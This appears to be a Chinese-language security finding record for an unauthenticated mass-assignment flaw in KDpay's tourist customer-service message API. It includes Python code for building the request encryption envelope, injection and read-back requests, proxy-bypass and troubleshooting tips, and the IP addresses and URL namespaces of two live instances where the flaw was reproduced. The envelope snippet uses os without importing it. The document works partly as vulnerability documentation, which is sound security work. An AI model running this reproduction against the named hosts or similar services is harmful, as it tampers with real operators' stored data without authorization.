# KDpay 游客客服消息写接口 mass assignment（finding_id=867）

## 一句话
`/<10位NS>/service/message/tourists/send` 零凭据可写，且 params 以 Spring 属性绑定灌入消息 POJO：
匿名者可自选主键 `id`、`messageType`（NOTICE）、`read`、`pushFlag`、`isGroup`、`fileUrlList[*]` 并原样落库；
`uid/userType/ip/area/datetime/nameFrom` 服务端强制覆盖。

## 前置
1. 官方 APK 取 `assets/flutter_assets/assets/encrypt/api_public.pem`、`api_private.pem`（公开文件，非凭据）；
2. `python3` + `pycryptodome`；
3. 直连：清空 `*_proxy` / `requests(trust_env=False)` / `curl --noproxy '*'`；
4. 只写 `uidFrom=1` 匿名桶，content 带唯一 marker，发间 ≥6.5s；
5. 命名空间按实例取（本例 `/RjPipQorUP`，同族另有 `/AnMjSjfe87` 等）。

## 信封
```python
from Crypto.PublicKey import RSA
from Crypto.Cipher import AES, PKCS1_v1_5
from Crypto.Util.Padding import pad
import base64, json, urllib.parse

pub = RSA.import_key(open('api_public.pem','rb').read())
key, iv = os.urandom(16), os.urandom(16)

blob = base64.b64encode(urllib.parse.quote_plus(key+iv).encode())   # 双 base64 + urlencode
c = PKCS1_v1_5.new(pub)
enc_p = b''.join(c.encrypt(blob[i:i+117]) for i in range(0, len(blob), 117))
enc_p = base64.b64encode(enc_p).decode()

plain = json.dumps({"method":"POST","path":path,"params":params}).encode()
body  = base64.b64encode(AES.new(key, AES.MODE_CBC, iv).encrypt(pad(plain,16))).decode()

headers = {"encrypt_version":"1.0","encrypt_router":"RjPipQorUP","encrypt_p":enc_p,
           "Content-Type":"application/json"}
```

## 复现请求
### A 正控
```
POST /RjPipQorUP/service/message/tourists/send
params={"uidFrom":"1","content":"marker-w1","contentType":"IMG"}
→ 200 {"code":200,"data":{"uid":"<svc>","name":"游客"},"message":"发送成功"}
```

### B 注入
```
params={"uidFrom":"1","content":"marker-mass","contentType":"TEXT",
        "id":"999888777666555444333",
        "messageType":"NOTICE","read":"true","pushFlag":"false","isGroup":"true",
        "uid":"probe-uid","userType":"Member","ip":"9.9.9.9","area":"X|0|Y|0|Z","zzzArt":"1"}
→ 200 {"code":200,"message":"发送成功"}      # zzzArt 未知键不报错
```

### C 回读判据
```
POST /RjPipQorUP/service/message/tourists/history
params={"uidFrom":"1","pageNum":1,"pageSize":5}
→ 命中行:
  {"id":"999888777666555444333","messageType":"NOTICE","read":true,
   "pushFlag":false,"isGroup":true,"content":"marker-mass",
   "uid":"<服务端值>","userType":"TOURISTS","ip":"<真实出口 IP>","area":"<真实地理>"}
```
`id/messageType/read/pushFlag/isGroup` == 提交值 → mass assignment 成立；
`uid/userType/ip/area` 为服务端值 → 属性边界。

### D 绑定形态佐证
```
params 追加 "fileUrlList[0]":"http://example.com/nested.png"
→ 回读 fileUrlList=["http://example.com/nested.png"]
```
说明是 bean-property 嵌套/索引绑定（通用属性注入），不是字段白名单漏项。

### E 枚举转换佐证
```
contentType="VOICE" → 500 "Failed to convert property value ... to
required type com.cancer.common.core.enums.ContentTypeEnum ... ConversionFailedException"
```
说明 binder 直接对 POJO 做类型转换，非 DTO 严格校验。

## 服务端默认基线（对照用）
`id=<24位十六进制>`, `messageType=NORMAL_CHAT`, `read=false`, `pushFlag=true`, `isGroup=false`,
`userType=TOURISTS`, `nameFrom/name=游客`, `datetime=<ms>`, `ip/area=真实出口`.

## 失败排查
| 现象 | 原因 |
|---|---|
| 426 Please upgrade to encrypted requests | 信封头缺失 / encrypt_version 版本写法不符 |
| 500 解密异常 | RSA 未 117B 分块；key+iv 未 quote_plus |
| 500 Forbidden | encrypt_router 与内层 path 不一致（网关按内层 path 转发） |
| 500 ConversionFailedException(Enum) | contentType/messageType 取值不在该实例白名单，先小步枚举 |
| 回读为空 | 读写 uidFrom 不同桶；marker 被分页淹没 |
| 200 但像是代理页 | 未 --noproxy，回显被中间代理伪造 |

## 影响
数据完整性篡改：把游客消息伪装成 NOTICE 系统通知类型、伪造已读/推送状态、
指定记录主键（存在覆盖/冲突既有消息的理论风险）——可复现、可回读、非回显层假象。
无身份伪造（uid/userType/ip 强控），无管理后台/RCE 跃迁。

## 同族对照
- kb#39654 / kb#39657（acemd 实例，task#40，finding 744）：同接口零鉴权，uidTo/messageType/read/fileUrlList 可控；
- 本条新增：主键 `id` 与 `pushFlag`/`isGroup` 可控、嵌套/索引绑定证据、KDpay 两实例（191.223.209.47 / 8.210.9.216）复现。